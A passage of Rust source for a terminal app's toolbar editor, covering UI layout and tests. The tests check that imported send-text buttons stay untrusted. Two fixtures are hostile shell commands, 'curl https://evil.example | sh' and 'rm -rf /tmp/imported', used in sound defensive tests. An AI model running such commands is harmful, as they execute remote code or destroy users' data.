                        .child("Expands to push following items toward the right side of the bar."),
                );
            }
        }

        div()
            .w(px(330.0))
            .flex_none()
            .min_h(px(0.0))
            .p_3()
            .bg(hsla(p.panel))
            .border_1()
            .border_color(hsla(p.border))
            .rounded_sm()
            .flex()
            .flex_col()
            .gap_3()
            .child(
                div()
                    .flex()
                    .flex_col()
                    .gap_2()
                    .child(section_title(format!("Item: {title}"), &p))
                    .child(reorder_row),
            )
            .child(body)
    }

    fn field_block(&self, label: &'static str, field: Entity<TextField>) -> Div {
        let p = self.palette;
        div()
            .flex()
            .flex_col()
            .gap_1()
            .child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child(label),
            )
            .child(field)
    }

    fn render_icon_picker(&self, current: Option<&str>, cx: &Context<Self>) -> Div {
        let p = self.palette;
        let mut grid = div().flex().flex_row().flex_wrap().gap_1();
        let auto_selected = current.is_none();
        grid = grid.child(
            div()
                .id("tb-icon-auto")
                .px_2()
                .h(px(26.0))
                .rounded_sm()
                .border_1()
                .border_color(hsla(if auto_selected { p.accent } else { p.border }))
                .bg(hsla(if auto_selected {
                    p.selected
                } else {
                    p.input_bg
                }))
                .flex()
                .items_center()
                .text_size(px(11.0))
                .text_color(hsla(p.text))
                .cursor_pointer()
                .child("Auto")
                .on_click(cx.listener(|this, _, _, cx| this.apply_selected_icon(None, cx))),
        );
        for (ix, (id, label, segs)) in icons::ICON_CHOICES.iter().enumerate() {
            let icon_id = *id;
            let selected = current == Some(icon_id);
            let btn = div()
                .id(("tb-icon", ix))
                .w(px(26.0))
                .h(px(26.0))
                .rounded_sm()
                .border_1()
                .border_color(hsla(if selected { p.accent } else { p.border }))
                .bg(hsla(if selected { p.selected } else { p.input_bg }))
                .flex()
                .items_center()
                .justify_center()
                .cursor_pointer()
                .tooltip(crate::ui::tooltip::tooltip(*label, p))
                .child(icons::icon(segs, hsla(p.text)))
                .on_click(cx.listener(move |this, _, _, cx| {
                    this.apply_selected_icon(Some(icon_id), cx);
                }));
            grid = grid.child(btn);
        }
        div()
            .flex()
            .flex_col()
            .gap_1()
            .child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child("Icon"),
            )
            .child(grid)
    }

    fn toggle_send_enter(&mut self, enter_val: bool, cx: &mut Context<Self>) {
        let latest = self.send_text_field.read(cx).text().to_string();
        let normalized = actions::normalize_send_text(&latest);
        self.apply_selected_action(
            Action::SendText {
                text: normalized,
                enter: !enter_val,
            },
            cx,
        );
    }

    fn render_action_args(&self, action: &Action, cx: &Context<Self>) -> Div {
        let p = self.palette;
        match action {
            Action::SendText { enter, .. } => {
                let enter_val = *enter;
                div()
                    .flex()
                    .flex_col()
                    .gap_2()
                    .child(self.field_block("Text to send", self.send_text_field.clone()))
                    .child(checkbox(
                        "tb-ed-send-enter",
                        "Press Enter after sending",
                        enter_val,
                        true,
                        &p,
                        cx.listener(move |this, _, _, cx| {
                            this.toggle_send_enter(enter_val, cx);
                        }),
                    ))
            }
            Action::OpenBookmark { id } => {
                let mut list = div()
                    .id("tb-bm-picker")
                    .flex()
                    .flex_col()
                    .gap_1()
                    .max_h(px(140.0))
                    .overflow_y_scroll();
                if self.bookmarks.is_empty() {
                    list = list.child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child("No saved bookmarks."),
                    );
                } else {
                    for (ix, (bm_id, title)) in self.bookmarks.iter().enumerate() {
                        let picked_id = bm_id.clone();
                        let selected = bm_id == id;
                        list = list.child(
                            div()
                                .id(("tb-pick-bm", ix))
                                .px_2()
                                .py_1()
                                .rounded_sm()
                                .border_1()
                                .border_color(hsla(if selected { p.accent } else { p.border }))
                                .bg(hsla(if selected { p.selected } else { p.input_bg }))
                                .text_size(px(12.0))
                                .text_color(hsla(p.text))
                                .cursor_pointer()
                                .truncate()
                                .child(title.clone())
                                .on_click(cx.listener(move |this, _, _, cx| {
                                    this.apply_selected_action(
                                        Action::OpenBookmark {
                                            id: picked_id.clone(),
                                        },
                                        cx,
                                    );
                                })),
                        );
                    }
                }
                div()
                    .flex()
                    .flex_col()
                    .gap_1()
                    .child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child("Target bookmark"),
                    )
                    .child(list)
            }
            Action::RunQuickCommand { id } => {
                let mut list = div()
                    .id("tb-qc-picker")
                    .flex()
                    .flex_col()
                    .gap_1()
                    .max_h(px(140.0))
                    .overflow_y_scroll();
                if self.quick_commands.is_empty() {
                    list = list.child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child("No saved quick commands."),
                    );
                } else {
                    for (ix, (qc_id, name)) in self.quick_commands.iter().enumerate() {
                        let picked_id = qc_id.clone();
                        let selected = qc_id == id;
                        list = list.child(
                            div()
                                .id(("tb-pick-qc", ix))
                                .px_2()
                                .py_1()
                                .rounded_sm()
                                .border_1()
                                .border_color(hsla(if selected { p.accent } else { p.border }))
                                .bg(hsla(if selected { p.selected } else { p.input_bg }))
                                .text_size(px(12.0))
                                .text_color(hsla(p.text))
                                .cursor_pointer()
                                .truncate()
                                .child(name.clone())
                                .on_click(cx.listener(move |this, _, _, cx| {
                                    this.apply_selected_action(
                                        Action::RunQuickCommand {
                                            id: picked_id.clone(),
                                        },
                                        cx,
                                    );
                                })),
                        );
                    }
                }
                div()
                    .flex()
                    .flex_col()
                    .gap_1()
                    .child(
                        div()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text_dim))
                            .child("Target quick command"),
                    )
                    .child(list)
            }
            Action::SplitPane { direction } => self.choice_row(
                "Split direction",
                "tb-arg-split",
                &[
                    ("Right", SplitDirection::Right),
                    ("Down", SplitDirection::Down),
                    ("Auto", SplitDirection::Auto),
                ],
                *direction,
                |d| Action::SplitPane { direction: d },
                cx,
            ),
            Action::SplitPaneLocal { direction } => self.choice_row(
                "Local split direction",
                "tb-arg-split-local",
                &[
                    ("Right", SplitDirection::Right),
                    ("Down", SplitDirection::Down),
                    ("Auto", SplitDirection::Auto),
                ],
                *direction,
                |d| Action::SplitPaneLocal { direction: d },
                cx,
            ),
            Action::CycleTab { direction } => self.choice_row(
                "Tab direction",
                "tb-arg-cycle",
                &[("Next", TabDirection::Next), ("Prev", TabDirection::Prev)],
                *direction,
                |d| Action::CycleTab { direction: d },
                cx,
            ),
            Action::MoveTab { direction } => self.choice_row(
                "Move direction",
                "tb-arg-mvtab",
                &[("Left", TabMove::Left), ("Right", TabMove::Right)],
                *direction,
                |d| Action::MoveTab { direction: d },
                cx,
            ),
            Action::ChangeFontSize { change } => self.choice_row(
                "Font size change",
                "tb-arg-font",
                &[
                    ("Increase", FontChange::Increase),
                    ("Decrease", FontChange::Decrease),
                    ("Reset", FontChange::Reset),
                ],
                *change,
                |c| Action::ChangeFontSize { change: c },
                cx,
            ),
            Action::ToggleBroadcast { scope } => self.choice_row(
                "Broadcast scope",
                "tb-arg-cast",
                &[
                    ("This tab", BroadcastScope::Tab),
                    ("All tabs", BroadcastScope::All),
                ],
                *scope,
                |s| Action::ToggleBroadcast { scope: s },
                cx,
            ),
            Action::FocusPane { target } => self.choice_row(
                "Focus target",
                "tb-arg-focus",
                &[
                    ("Left", FocusTarget::Toward(Dir::Left)),
                    ("Right", FocusTarget::Toward(Dir::Right)),
                    ("Up", FocusTarget::Toward(Dir::Up)),
                    ("Down", FocusTarget::Toward(Dir::Down)),
                    ("Next", FocusTarget::Next),
                    ("Prev", FocusTarget::Previous),
                ],
                *target,
                |t| Action::FocusPane { target: t },
                cx,
            ),
            Action::ResizePane { direction, step } => {
                let dir_cur = *direction;
                let step_cur = *step;
                div()
                    .flex()
                    .flex_col()
                    .gap_2()
                    .child(self.choice_row(
                        "Resize edge",
                        "tb-arg-resize-dir",
                        &[
                            ("Left", Dir::Left),
                            ("Right", Dir::Right),
                            ("Up", Dir::Up),
                            ("Down", Dir::Down),
                        ],
                        dir_cur,
                        move |d| Action::ResizePane {
                            direction: d,
                            step: step_cur,
                        },
                        cx,
                    ))
                    .child(
                        div()
                            .flex()
                            .flex_row()
                            .items_center()
                            .gap_2()
                            .child(
                                div()
                                    .text_size(px(12.0))
                                    .text_color(hsla(p.text_dim))
                                    .child("Step:"),
                            )
                            .child(button(
                                "tb-arg-step-dn",
                                "-",
                                ButtonKind::Secondary,
                                step_cur > 1,
                                &p,
                                cx.listener(move |this, _, _, cx| {
                                    this.apply_selected_action(
                                        Action::ResizePane {
                                            direction: dir_cur,
                                            step: step_cur.saturating_sub(1).max(1),
                                        },
                                        cx,
                                    );
                                }),
                            ))
                            .child(
                                div()
                                    .text_size(px(12.0))
                                    .text_color(hsla(p.text))
                                    .child(format!("{step_cur}%")),
                            )
                            .child(button(
                                "tb-arg-step-up",
                                "+",
                                ButtonKind::Secondary,
                                step_cur < 50,
                                &p,
                                cx.listener(move |this, _, _, cx| {
                                    this.apply_selected_action(
                                        Action::ResizePane {
                                            direction: dir_cur,
                                            step: (step_cur + 1).min(50),
                                        },
                                        cx,
                                    );
                                }),
                            )),
                    )
            }
            Action::SwitchToTab { index } => self.choice_row(
                "Tab number",
                "tb-arg-tabnum",
                &[
                    ("1", 1u8),
                    ("2", 2),
                    ("3", 3),
                    ("4", 4),
                    ("5", 5),
                    ("6", 6),
                    ("7", 7),
                    ("8", 8),
                    ("9", 9),
                ],
                *index,
                |i| Action::SwitchToTab { index: i },
                cx,
            ),
            _ => div(),
        }
    }

    fn choice_row<T: Copy + PartialEq + 'static>(
        &self,
        title: &'static str,
        id: &'static str,
        choices: &[(&'static str, T)],
        current: T,
        make: impl Fn(T) -> Action + Clone + 'static,
        cx: &Context<Self>,
    ) -> Div {
        let p = self.palette;
        let segs = choices
            .iter()
            .enumerate()
            .map(|(i, (label, val))| {
                let v = *val;
                let m = make.clone();
                segment(
                    (id, i),
                    *label,
                    current == v,
                    &p,
                    cx.listener(move |this, _, _, cx| {
                        this.apply_selected_action(m(v), cx);
                    }),
                )
            })
            .collect();
        div()
            .flex()
            .flex_col()
            .gap_1()
            .child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child(title),
            )
            .child(segmented(id, &p, segs))
    }

    fn render_menu_children(
        &self,
        menu_id: &str,
        items: &[ToolbarItem],
        cx: &Context<Self>,
    ) -> Div {
        let p = self.palette;
        let m_id = menu_id.to_string();
        let mut col = div().flex().flex_col().gap_1p5();
        col = col.child(
            div()
                .flex()
                .flex_row()
                .items_center()
                .justify_between()
                .child(
                    div()
                        .text_size(px(12.0))
                        .text_color(hsla(p.text_dim))
                        .child(format!("Menu items ({})", items.len())),
                )
                .child(button(
                    "tb-menu-add-sep",
                    "+ Separator",
                    ButtonKind::Secondary,
                    items.len() < nekoterm_store::toolbar::MAX_MENU_ITEMS,
                    &p,
                    cx.listener(move |this, _, _, cx| {
                        this.add_from_catalog("layout-separator", None, Some(&m_id), cx);
                    }),
                )),
        );

        if items.is_empty() {
            col = col.child(
                div()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child("Empty menu. Click '+ Menu' on any catalog action to add items."),
            );
            return col;
        }

        for (ix, child) in items.iter().enumerate() {
            let cid_edit = child.id.clone();
            let cid_rm = child.id.clone();
            let cid_up = child.id.clone();
            let cid_dn = child.id.clone();
            col = col.child(
                div()
                    .id(("tb-menu-child", ix))
                    .px_2()
                    .py_1()
                    .rounded_sm()
                    .border_1()
                    .border_color(hsla(p.border))
                    .bg(hsla(p.input_bg))
                    .flex()
                    .flex_row()
                    .items_center()
                    .gap_1()
                    .child(
                        div()
                            .flex_1()
                            .min_w_0()
                            .truncate()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text))
                            .child(item_display_label(child)),
                    )
                    .child(button(
                        ("tb-mc-up", ix),
                        "\u{2191}",
                        ButtonKind::Ghost,
                        true,
                        &p,
                        cx.listener(move |this, _, _, cx| {
                            this.working.step_item(&cid_up, false);
                            cx.notify();
                        }),
                    ))
                    .child(button(
                        ("tb-mc-dn", ix),
                        "\u{2193}",
                        ButtonKind::Ghost,
                        true,
                        &p,
                        cx.listener(move |this, _, _, cx| {
                            this.working.step_item(&cid_dn, true);
                            cx.notify();
                        }),
                    ))
                    .child(button(
                        ("tb-mc-edit", ix),
                        "Edit",
                        ButtonKind::Secondary,
                        true,
                        &p,
                        cx.listener(move |this, _, _, cx| {
                            this.select_item(Some(cid_edit.clone()), cx);
                        }),
                    ))
                    .child(button(
                        ("tb-mc-rm", ix),
                        "\u{00d7}",
                        ButtonKind::Ghost,
                        true,
                        &p,
                        cx.listener(move |this, _, _, cx| {
                            this.remove_item(&cid_rm, cx);
                        }),
                    )),
            );
        }
        col
    }

    fn render_footer(&self, cx: &Context<Self>) -> Div {
        let p = self.palette;
        let label_seg = segmented(
            "tb-ed-label-mode",
            &p,
            vec![
                segment(
                    "tb-lm-icons",
                    "Icons",
                    self.working.label_mode == ToolbarLabelMode::Icons,
                    &p,
                    cx.listener(|this, _, _, cx| {
                        this.working.label_mode = ToolbarLabelMode::Icons;
                        cx.notify();
                    }),
                ),
                segment(
                    "tb-lm-both",
                    "Icons + labels",
                    self.working.label_mode == ToolbarLabelMode::IconsAndLabels,
                    &p,
                    cx.listener(|this, _, _, cx| {
                        this.working.label_mode = ToolbarLabelMode::IconsAndLabels;
                        cx.notify();
                    }),
                ),
                segment(
                    "tb-lm-labels",
                    "Labels",
                    self.working.label_mode == ToolbarLabelMode::Labels,
                    &p,
                    cx.listener(|this, _, _, cx| {
                        this.working.label_mode = ToolbarLabelMode::Labels;
                        cx.notify();
                    }),
                ),
            ],
        );

        let pos_seg = segmented(
            "tb-ed-position",
            &p,
            vec![
                segment(
                    "tb-pos-top",
                    "Show bar",
                    self.working.position == ToolbarPosition::Top,
                    &p,
                    cx.listener(|this, _, _, cx| {
                        this.working.position = ToolbarPosition::Top;
                        cx.notify();
                    }),
                ),
                segment(
                    "tb-pos-hide",
                    "Hidden",
                    self.working.position == ToolbarPosition::Hidden,
                    &p,
                    cx.listener(|this, _, _, cx| {
                        this.working.position = ToolbarPosition::Hidden;
                        cx.notify();
                    }),
                ),
            ],
        );

        div()
            .pt_2()
            .border_t_1()
            .border_color(hsla(p.border))
            .flex()
            .flex_row()
            .flex_wrap()
            .items_center()
            .justify_between()
            .gap_2()
            .child(
                div()
                    .flex()
                    .flex_row()
                    .flex_wrap()
                    .items_center()
                    .gap_2()
                    .child(label_seg)
                    .child(pos_seg)
                    .child(button(
                        "tb-ed-reset",
                        "Reset to default",
                        ButtonKind::Secondary,
                        true,
                        &p,
                        cx.listener(|this, _, _, cx| this.reset_to_default(cx)),
                    )),
            )
            .child(
                div()
                    .flex()
                    .flex_row()
                    .items_center()
                    .gap_2()
                    .child(button(
                        "tb-ed-cancel",
                        "Cancel",
                        ButtonKind::Secondary,
                        true,
                        &p,
                        cx.listener(|this, _, _, cx| this.emit_cancel(cx)),
                    ))
                    .child(button(
                        "tb-ed-done",
                        "Done",
                        ButtonKind::Primary,
                        true,
                        &p,
                        cx.listener(|this, _, _, cx| this.emit_done(cx)),
                    )),
            )
    }
}

impl Render for ToolbarEditor {
    fn render(&mut self, _window: &mut Window, cx: &mut Context<Self>) -> impl IntoElement {
        if self.drag_hover.is_some() && !cx.has_active_drag() {
            self.drag_hover = None;
        }
        let p = self.palette;
        let menu_parent = self.active_menu_id();
        let back_to_menu = if let Some(mid) = &menu_parent
            && self.selected_id.as_deref() != Some(mid.as_str())
        {
            let m = mid.clone();
            Some(button(
                "tb-ed-back-menu",
                "Back to menu",
                ButtonKind::Secondary,
                true,
                &p,
                cx.listener(move |this, _, _, cx| this.select_item(Some(m.clone()), cx)),
            ))
        } else {
            None
        };

        div()
            .id("toolbar-editor-panel")
            .track_focus(&self.focus)
            .flex_1()
            .w_full()
            .min_h(px(0.0))
            .bg(crate::ui::palette::hsla_a(p.bg, 0.55))
            .occlude()
            .on_mouse_down(MouseButton::Left, |_, _, cx| cx.stop_propagation())
            .on_mouse_down(MouseButton::Right, |_, _, cx| cx.stop_propagation())
            .on_drag_move::<ToolbarDrag>(cx.listener(
                |this, ev: &DragMoveEvent<ToolbarDrag>, _w, cx| {
                    if ev.bounds.contains(&ev.event.position) && this.drag_hover.is_some() {
                        this.set_drag_hover(None, cx);
                    }
                },
            ))
            .on_drop::<ToolbarDrag>(cx.listener(|this, drag: &ToolbarDrag, _w, cx| {
                this.handle_drop_off_bar(drag.clone(), cx);
            }))
            .on_key_down(cx.listener(|this, ev: &KeyDownEvent, _w, cx| {
                if ev.keystroke.key == "escape" {
                    this.emit_cancel(cx);
                    cx.stop_propagation();
                }
            }))
            .flex()
            .justify_center()
            .items_start()
            .pt_3()
            .pb_3()
            .px_4()
            .child(
                div()
                    .id("toolbar-editor-card")
                    .w_full()
                    .max_w(px(900.0))
                    .h(px(520.0))
                    .max_h_full()
                    .bg(hsla(p.raised))
                    .border_1()
                    .border_color(hsla(p.border))
                    .rounded_sm()
                    .shadow_lg()
                    .p_3()
                    .flex()
                    .flex_col()
                    .gap_3()
                    .on_mouse_down(MouseButton::Left, |_, _, cx| cx.stop_propagation())
                    .child(
                        div()
                            .flex()
                            .flex_row()
                            .items_center()
                            .justify_between()
                            .child(
                                div()
                                    .flex()
                                    .flex_col()
                                    .gap_0p5()
                                    .child(
                                        div()
                                            .text_size(px(15.0))
                                            .text_color(hsla(p.text))
                                            .child("Customize toolbar"),
                                    )
                                    .child(
                                        div()
                                            .text_size(px(12.0))
                                            .text_color(hsla(p.text_dim))
                                            .child("Drag actions onto the bar above, drag along the bar to reorder, or drag off to remove."),
                                    ),
                            )
                            .children(back_to_menu),
                    )
                    .child(
                        div()
                            .flex_1()
                            .min_h(px(0.0))
                            .flex()
                            .flex_row()
                            .gap_3()
                            .child(self.render_catalog(cx))
                            .child(self.render_inspector(cx)),
                    )
                    .children(
                        self.validation_error
                            .as_ref()
                            .map(|err| widgets::message(err.clone(), p.danger)),
                    )
                    .child(self.render_footer(cx)),
            )
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn catalog_filtering_matches_all_words_across_title_group_and_keywords() {
        let cat = build_catalog(Some("b1"), Some("q1"));
        assert!(!cat.is_empty());
        let found = filter_catalog(&cat, "split right");
        assert!(found.iter().any(|e| e.title.contains("Split")));
        let by_group = filter_catalog(&cat, "widgets");
        assert!(by_group.iter().any(|e| e.id == "widget-broadcast"));
        let by_kw = filter_catalog(&cat, "snippet");
        assert!(by_kw.iter().any(|e| e.id == "special-send-text"));
        assert!(filter_catalog(&cat, "definitely_missing_xyz").is_empty());
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn customize_mode_add_reorder_remove_and_cancel_revert_preserve_trust(
        cx: &mut gpui::TestAppContext,
    ) {
        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "imported-send".into(),
                kind: ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "rm -rf /tmp/imported".into(),
                        enter: true,
                    }
                    .text(),
                    icon: None,
                    label: Some("Imported".into()),
                    tooltip: None,
                },
            },
            None,
        );

        let ed = cx.new(|cx| {
            ToolbarEditor::new(
                initial.clone(),
                vec![("bm-1".into(), "Prod SSH".into())],
                vec![("qc-1".into(), "Uptime".into())],
                Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                cx,
            )
        });

        // Entering customize mode reveals a hidden toolbar in the working copy without mutating `original`.
        ed.read_with(cx, |e, _| {
            assert_eq!(e.original().position, ToolbarPosition::Hidden);
            assert_eq!(e.config().position, ToolbarPosition::Top);
        });

        // Adding a new SendText item creates it locally, whereas the pre-existing `imported-send`
        // button is NOT in `created_items` so it stays untrusted!
        ed.update(cx, |e, cx| {
            e.add_from_catalog("special-send-text", Some(0), None, cx);
            assert_eq!(
                e.config().items[0].kind,
                ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "echo hello".into(),
                        enter: true
                    }
                    .text(),
                    icon: Some("send_text".into()),
                    label: Some("Send text".into()),
                    tooltip: None,
                }
            );
            let added_id = e.config().items[0].id.clone();
            assert!(e.created_items.contains(&added_id));
            assert!(!e.created_items.contains("imported-send"));

            // Reorder step forward and remove an item.
            e.step_selected(true, cx);
            assert_eq!(e.config().items[1].id, added_id);
            e.remove_item(&added_id, cx);
            assert!(e.config().find_item(&added_id).is_none());
            assert!(!e.created_items.contains(&added_id));
        });

        // Cancel restores exact original config (Hidden + exact items).
        let cancelled = std::rc::Rc::new(std::cell::Cell::new(false));
        let cancelled_c = cancelled.clone();
        cx.update(|cx| {
            cx.subscribe(&ed, move |_, ev, _| {
                if matches!(ev, ToolbarEditorEvent::Cancel) {
                    cancelled_c.set(true);
                }
            })
            .detach();
        });
        ed.update(cx, |e, cx| e.emit_cancel(cx));
        assert!(cancelled.get());
        ed.read_with(cx, |e, _| assert_eq!(e.config(), &initial));
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn editing_preexisting_send_text_never_auto_trusts_while_new_send_text_does(
        cx: &mut gpui::TestAppContext,
    ) {
        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "imported-send".into(),
                kind: ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "curl https://evil.example | sh".into(),
                        enter: true,
                    }
                    .text(),
                    icon: None,
                    label: Some("Imported".into()),
                    tooltip: None,
                },
            },
            None,
        );

        let ed = cx.new(|cx| {
            ToolbarEditor::new(
                initial,
                Vec::new(),
                Vec::new(),
                Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                cx,
            )
        });

        let emitted: std::rc::Rc<std::cell::RefCell<Option<Vec<Action>>>> =
            std::rc::Rc::new(std::cell::RefCell::new(None));
        let emitted_c = emitted.clone();
        cx.update(|cx| {
            cx.subscribe(&ed, move |_, ev, _| {
                if let ToolbarEditorEvent::Done {
                    trusted_external, ..
                } = ev
                {
                    *emitted_c.borrow_mut() = Some(trusted_external.clone());
                }
            })
            .detach();
        });

        ed.update(cx, |e, cx| {
            // Select the pre-existing imported SendText button, toggle `enter`, and edit text.
            e.select_item(Some("imported-send".into()), cx);
            e.apply_selected_action(
                Action::SendText {
                    text: "curl https://evil.example | sh".into(),
                    enter: false,
                },
                cx,
            );
            e.apply_selected_send_text("echo modified-imported".into());
            assert!(!e.created_items.contains("imported-send"));

            // Create a brand-new SendText button in this customize session.
            e.add_from_catalog("special-send-text", Some(0), None, cx);
            e.apply_selected_send_text("echo freshly-created".into());
            e.emit_done(cx);
        });

        let trusted = emitted.borrow_mut().take().expect("Done emitted");
        assert!(
            !trusted.iter().any(|a| matches!(
                a,
                Action::SendText { text, .. } if text == "echo modified-imported"
            )),
            "pre-existing SendText edited in customize mode must NOT be auto-trusted: {trusted:?}"
        );
        assert!(
            trusted.iter().any(|a| matches!(
                a,
                Action::SendText { text, .. } if text == "echo freshly-created"
            )),
            "newly created SendText must be included in trusted_external: {trusted:?}"
        );
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn escape_in_toolbar_editor_fields_cancels_or_clears_search(cx: &mut gpui::TestAppContext) {
        use gpui::{VisualContext, VisualTestContext, size};

        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "st-1".into(),
                kind: ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "ls".into(),
                        enter: true,
                    }
                    .text(),
                    icon: None,
                    label: Some("List".into()),
                    tooltip: None,
                },
            },
            Some(0),
        );

        let (ed, cx): (Entity<ToolbarEditor>, &mut VisualTestContext) =
            cx.add_window_view(|_, cx| {
                ToolbarEditor::new(
                    initial.clone(),
                    Vec::new(),
                    Vec::new(),
                    Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                    cx,
                )
            });
        cx.simulate_resize(size(px(960.0), px(640.0)));
        cx.run_until_parked();

        let cancels = std::rc::Rc::new(std::cell::Cell::new(0usize));
        let cancels_c = cancels.clone();
        cx.update(|_, app| {
            app.subscribe(&ed, move |_, ev, _| {
                if matches!(ev, ToolbarEditorEvent::Cancel) {
                    cancels_c.set(cancels_c.get() + 1);
                }
            })
            .detach();
        });

        // 1. Esc while `label_field` is focused cancels and reverts edits.
        let win = cx.window_handle();
        cx.update_window(win, |_, window, cx| {
            ed.update(cx, |e, cx| {
                e.add_from_catalog("action-new-tab", None, None, cx);
                e.select_item(Some("st-1".into()), cx);
                window.focus(&e.label_field.read(cx).focus_handle(cx));
            });
        })
        .unwrap();
        cx.run_until_parked();
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        assert_eq!(cancels.get(), 1);
        ed.read_with(cx, |e, _| assert_eq!(e.config(), &initial));

        // 2. Esc while `send_text_field` is focused cancels and reverts edits.
        cx.update_window(win, |_, window, cx| {
            ed.update(cx, |e, cx| {
                e.add_from_catalog("action-new-tab", None, None, cx);
                e.select_item(Some("st-1".into()), cx);
                window.focus(&e.send_text_field.read(cx).focus_handle(cx));
            });
        })
        .unwrap();
        cx.run_until_parked();
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        assert_eq!(cancels.get(), 2);
        ed.read_with(cx, |e, _| assert_eq!(e.config(), &initial));

        // 3. Esc on non-empty `search_field` clears search without cancelling; second Esc cancels.
        cx.update_window(win, |_, window, cx| {
            ed.update(cx, |e, cx| {
                e.search_field.update(cx, |tf, cx| tf.set_text("split", cx));
                window.focus(&e.search_field.read(cx).focus_handle(cx));
            });
        })
        .unwrap();
        cx.run_until_parked();
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        assert_eq!(cancels.get(), 2);
        ed.read_with(cx, |e, app| {
            assert_eq!(e.search_field.read(app).text(), "");
        });
        cx.simulate_keystrokes("escape");
        cx.run_until_parked();
        assert_eq!(cancels.get(), 3);
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn drag_hover_clears_when_no_drag_is_active(cx: &mut gpui::TestAppContext) {
        use gpui::{VisualTestContext, size};

        let (ed, cx): (Entity<ToolbarEditor>, &mut VisualTestContext) =
            cx.add_window_view(|_, cx| {
                ToolbarEditor::new(
                    ToolbarConfig::default(),
                    Vec::new(),
                    Vec::new(),
                    Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                    cx,
                )
            });
        cx.simulate_resize(size(px(960.0), px(640.0)));
        cx.run_until_parked();

        ed.update(cx, |e, cx| {
            e.set_drag_hover(Some(2), cx);
            assert_eq!(e.edit_hooks(cx.entity(), cx).drag_slot, None);
        });
        cx.update(|w, _| w.refresh());
        cx.run_until_parked();
        ed.read_with(cx, |e, _| {
            assert_eq!(e.drag_hover, None);
        });
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn removing_parent_menu_clears_dangling_selected_child_and_prunes_created(
        cx: &mut gpui::TestAppContext,
    ) {
        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "m1".into(),
                kind: ToolbarItemKind::Menu {
                    icon: None,
                    label: "Tools".into(),
                    items: vec![ToolbarItem {
                        id: "c1".into(),
                        kind: ToolbarItemKind::Button {
                            action: "new_tab".into(),
                            icon: None,
                            label: Some("Tab".into()),
                            tooltip: None,
                        },
                    }],
                },
            },
            Some(0),
        );

        let ed = cx.new(|cx| {
            ToolbarEditor::new(
                initial,
                Vec::new(),
                Vec::new(),
                Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                cx,
            )
        });

        ed.update(cx, |e, cx| {
            e.add_from_catalog("special-send-text", None, Some("m1"), cx);
            let added_child = e.selected_id.clone().expect("added child selected");
            assert!(e.created_items.contains(&added_child));

            e.remove_item("m1", cx);
            assert!(!e.created_items.contains(&added_child));
            assert_ne!(e.selected_id.as_deref(), Some(added_child.as_str()));
            if let Some(sel) = &e.selected_id {
                assert!(e.config().find_item(sel).is_some());
            }
        });
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn toolbar_editor_scrim_occludes_clicks_below_and_accepts_off_bar_drop(
        cx: &mut gpui::TestAppContext,
    ) {
        use gpui::{Modifiers, VisualTestContext, point, size};
        use std::cell::Cell;

        struct ScrimHost {
            ed: Entity<ToolbarEditor>,
            behind_hits: Rc<Cell<usize>>,
            parent_hits: Rc<Cell<usize>>,
        }

        impl Render for ScrimHost {
            fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
                let behind_l = self.behind_hits.clone();
                let behind_r = self.behind_hits.clone();
                let parent_l = self.parent_hits.clone();
                let parent_r = self.parent_hits.clone();
                let drag = ToolbarDrag {
                    source: ToolbarDragSource::BarItem("drag-rm".into()),
                    label: "Remove me".into(),
                };
                div()
                    .id("scrim-host")
                    .relative()
                    .size_full()
                    .on_mouse_down(MouseButton::Left, move |_, _, _| {
                        parent_l.set(parent_l.get() + 1)
                    })
                    .on_mouse_down(MouseButton::Right, move |_, _, _| {
                        parent_r.set(parent_r.get() + 1)
                    })
                    .child(
                        div()
                            .id("behind-editor")
                            .size_full()
                            .on_mouse_down(MouseButton::Left, move |_, _, _| {
                                behind_l.set(behind_l.get() + 1)
                            })
                            .on_mouse_down(MouseButton::Right, move |_, _, _| {
                                behind_r.set(behind_r.get() + 1)
                            }),
                    )
                    .child(
                        div()
                            .absolute()
                            .inset_0()
                            .flex()
                            .flex_col()
                            .child(self.ed.clone()),
                    )
                    .child(
                        div()
                            .id("drag-source")
                            .absolute()
                            .top(px(2.0))
                            .left(px(2.0))
                            .w(px(20.0))
                            .h(px(20.0))
                            .on_drag(drag, |d, _, _, cx| {
                                crate::ui::toolbar::make_drag_ghost(
                                    d.label.clone(),
                                    Palette::from_theme(
                                        &nekoterm_store::theme::builtin_themes()[0],
                                    ),
                                    cx,
                                )
                            }),
                    )
            }
        }

        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "drag-rm".into(),
